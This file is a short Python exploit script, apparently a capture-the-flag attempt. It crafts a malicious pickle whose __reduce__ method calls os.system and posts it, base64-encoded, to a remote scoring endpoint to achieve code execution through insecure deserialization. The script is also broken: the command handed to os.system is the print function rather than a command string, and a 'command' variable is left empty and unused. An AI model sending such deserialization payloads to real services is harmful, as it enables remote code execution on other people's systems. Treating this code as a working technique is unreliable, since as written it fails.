import requests
import base64
import pickle
import os

command = ''


class rce(object):
    def __reduce__(self):
        cmd = (print)
        return os.system, (cmd,)


obj = pickle.dumps({"thing": [1, 2, rce()]})
input_data = base64.b64encode(obj).decode()


def query(input_data):
    response = requests.post("http://pickle.advml.com/score", json={"data": input_data})
    return response.json()


print("result: ", query(input_data))
